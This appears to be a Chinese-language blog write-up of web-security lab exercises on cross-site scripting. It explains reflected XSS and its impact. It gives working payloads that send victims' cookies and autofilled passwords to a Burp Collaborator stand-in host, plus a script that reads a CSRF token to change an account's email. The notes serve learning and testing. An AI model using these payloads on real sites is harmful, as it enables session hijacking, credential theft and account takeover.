---
title: XSS
date: 2026-12-24
---
# XSS（跨站脚本攻击）

## 什么是XSS
跨站脚本攻击（XSS）是一种网络安全漏洞，它能让攻击者干扰用户与存在漏洞的应用程序之间的交互。这类漏洞可以绕过同源策略，而该策略原本用于隔离不同网站。跨站脚本漏洞通常能让攻击者冒充受害者用户，执行该用户能执行的任何操作，并访问该用户的任何数据。如果受害用户在产品内拥有较高的访问权限，攻击者就可能完全控制该产品的全部功能和所有数据。

## XSS 是如何工作的
跨站脚本攻击通过操纵存在漏洞的网站，让网站向用户返回恶意的 JavaScript，从而达到攻击目的。恶意代码一旦在受害者的浏览器中执行，攻击者就可能完全破坏受害者与该应用的交互。

## XSS的概念验证
你可以注入一个载荷，让浏览器执行任意 JavaScript，以此确认大多数 XSS 漏洞。长期以来，用 `alert()` 函数来达成这个目的是常见做法，因为它够短、无害，而且一旦成功调用几乎不可能错过。事实上，在模拟受害者的浏览器里调用 `alert()`，就解决了我们大多数 XSS 实验室的问题。
不幸的是，如果你用 Chrome，会有个小问题。从 92 版起（2021 年 7 月 20 日），跨源 iframe 被禁止调用 `alert()`。由于这类 iframe 常被用来构造更高级的 XSS 攻击，有时你需要改用替代的 PoC 载荷。这种情况下我们推荐 `print()` 函数。如果你对这个变化以及我们推荐它的原因感兴趣，可以看看我们关于这一主题的博客文章。
由于我们实验室里的模拟受害者用的是 Chrome，我们修改了受影响的实验室，使它们用 `print()` 也能通过。我们在说明书的对应位置标明了这一点。

## XSS攻击的类型有哪些？
XSS 攻击主要有三种类型：
- **反射型 XSS**：恶意脚本来自当前 HTTP 请求。
- **存储型 XSS**：恶意脚本来自网站数据库。
- **DOM 型 XSS**：漏洞存在于客户端代码而不是服务器端代码中。

## 反射型XSS
### 什么是反射型xss？
当应用程序接收到 HTTP 请求中的数据，并以不安全的方式把这些数据包含进即时响应里，就会产生反射型跨站脚本（也称 XSS）。
假设一个网站有一个搜索功能，它通过 URL 参数接收用户提供的搜索词：

```
https://insecure-website.com/search?term=gift
```

应用程序在对此 URL 的响应中回显了这个搜索词：

```html
<p>You searched for: gift</p>
```

假设应用程序不对数据做其他处理，攻击者就可以构造如下攻击：

```
https://insecure-website.com/search?term=<script>/*+Bad+stuff+here...+*/</script>
```

此 URL 会生成如下响应：

```html
<p>You searched for: <script>/* Bad stuff here... */</script></p>
```

如果应用程序的其他用户请求攻击者的 URL，那么攻击者提供的脚本将在受害者用户的浏览器中执行，并结合其与应用程序的会话情境。

### 例1：将 XSS 映射到 HTML 上下文中，且未编码
用 `<script>alert(1)</script>` 就过了

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_24_1.png)

### 反射型 XSS 攻击的影响
如果攻击者能控制受害者浏览器中执行的脚本，通常就足以完全控制该用户。攻击者可以：
- 在应用中执行该用户能执行的任何操作。
- 查看该用户能查看的任何信息。
- 修改该用户能修改的任何信息。
- 与其他用户交互，包括看起来是受害者本人发起的恶意攻击。
攻击者可以通过多种方式诱导受害者发出自己构造的请求，来实施反射型 XSS 攻击：把链接放在自己控制的网站上，或放在允许用户生成内容的网站上，或者通过电子邮件、推特等消息渠道发送。攻击可以直接针对某个已知用户，也可以是无差别地针对应用的任何用户。
由于这类攻击需要外部传递机制，反射型 XSS 的影响通常小于存储型 XSS；后者的攻击可以完全在受影响的站点内部完成。

## 利用跨站脚本漏洞
传统上，证明发现 XSS 漏洞的方法是调用 `alert()` 函数弹出一个窗口。这并不是因为 XSS 与弹窗有什么关系，只是用来证明你能在某个域上执行任意 JavaScript。你可能会注意到有人使用 `alert(document.domain)`，这是明确表明 JavaScript 运行在哪个域上的方式。
有时你还想更进一步，用一个完整的 PoC 漏洞利用来证明 XSS 漏洞确实存在。本节将讨论利用 XSS 漏洞的三种最流行也最强大的方式。

### 利用 XSS 窃取 Cookie
窃取 cookie 是利用 XSS 的传统手段。大多数 Web 应用程序都用 cookie 处理会话。你可以利用跨站脚本漏洞，把受害者的 cookies 发送到自己的域名，再手动把 cookie 注入浏览器，冒充受害者。
实践中，这种方法有几个明显的局限：
- 受害者可能没有登录。
- 许多应用用 `HttpOnly` 标志让 Cookie 不对 JavaScript 可见。
- 会话可能因其他因素被锁定，比如用户的 IP 地址。
- 会话可能在你劫持它之前就已经超时。


## 例2：利用跨站脚本窃取 Cookie
这题让我们利用 XSS 去获取 Cookie，我们用 BP 的 Collaborator，payload 用
```html
<script>
fetch('https://BURP-COLLABORATOR-SUBDOMAIN', {
  method: 'POST',
  mode: 'no-cors',
  body: document.cookie
});
</script>
```

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_25_1.png)

然后我们在 Collaborator 的 HTTP 中可以看到用户触发了 XSS payload，将 Cookie 发给了 Collaborator。我们可以在请求包中看到 Cookie

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_25_2.png)

然后带着 Cookie 访问就可以了

![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_25_3.png)

利用跨站脚本捕获密码
如今，许多用户都有密码管理器，会自动填充他们的密码。你可以利用这一点，输入密码，读出自动填充的密码，并将其发送到你自己的域名。这种技术避免了大部分与盗取 Cookie 相关的问题，甚至还能访问受害者重复使用同一密码的所有其他账户。
该技术的主要缺点是，它仅适用于拥有执行密码自动填充功能的密码管理器的用户。（当然，如果用户没有保存密码，你仍然可以通过本地钓鱼攻击尝试获取他们的密码，但这并不完全相同。）

## 例3：利用跨站脚本捕获密码

这题和例2的原理一样，不过 payload 用

```html
<input name=username id=username>
<input type=password name=password onchange="if(this.value.length)fetch('https://BURP-COLLABORATOR-SUBDOMAIN',{
method:'POST',
mode: 'no-cors',
body:username.value+':'+this.value
});">
```

然后在 Collaborator 获取账号和密码
![2026_12_16_2.png](https://testingcf.jsdelivr.net/gh/Min-2233/min-2233-imag@main/2026_12_25_4.png)

## 利用跨站脚本绕过 CSRF 保护
XSS 使攻击者能够在网站上完成几乎所有合法用户能做的事情。通过在受害者的浏览器中执行任意 JavaScript，XSS 允许你像受害者用户一样执行各种操作。例如，你可以让受害者发送消息、接受好友请求、提交源代码仓库的后门，或者转移一些比特币。
有些网站允许已登录的用户无需重新输入密码即可更改邮箱地址。如果你在这些网站上发现了 XSS 漏洞，就可以利用它来窃取 CSRF 令牌。通过令牌，你可以将受害者的电子邮件地址更改为你控制的邮箱。然后你可以触发密码重置以获取账户访问权限。
这种攻击方式将 XSS（用来窃取 CSRF 令牌）与 CSRF 通常针对的功能结合在一起。传统 CSRF 是一种“单向”漏洞，攻击者可以诱使受害者发送请求但无法看到响应，而 XSS 则支持“双向”通信。这使得攻击者既能发送任意请求，又能读取响应，从而形成一种绕过反 CSRF 防御的混合攻击。
（CSRF 令牌对 XSS 无效，因为 XSS 允许攻击者直接从响应中读取令牌值。）

## 例4：利用 XSS 绕过 CSRF 防御
用以下payload，
```html
<script>
var req = new XMLHttpRequest();
req.onload = handleResponse;
req.open('get','/my-account',true);
req.send();
function handleResponse() {
    var token = this.responseText.match(/name="csrf" value="(\w+)"/)[1];
    var changeReq = new XMLHttpRequest();
    changeReq.open('post', '/my-account/change-email', true);
    changeReq.send('csrf='+token+'&email=test@test.com')
};
</script>
```
## 不同情境下的反射 XSS
反射跨站脚本有许多不同的类型。应用响应中所反射数据的位置决定了利用该数据所需的有效载荷类型，也可能影响漏洞的影响。

此外，如果应用程序在提交的数据被反映之前对其进行任何验证或其他处理，这通常会影响所需的 XSS 负载类型。

## 跨站脚本上下文
测反射型 XSS 和存储型 XSS，关键是：

- 找出你的输入被写进响应的哪个位置，以及它落在该位置的哪种 HTML 结构里（标签之间、属性值里、<script> 里……）。
- 看服务端对这些字符做了什么处理：是原样输出、编码转义、删改字符，还是直接拦截请求。
- 根据前两步的判断写出能生效的 payload，发出去试，看浏览器是否真的执行

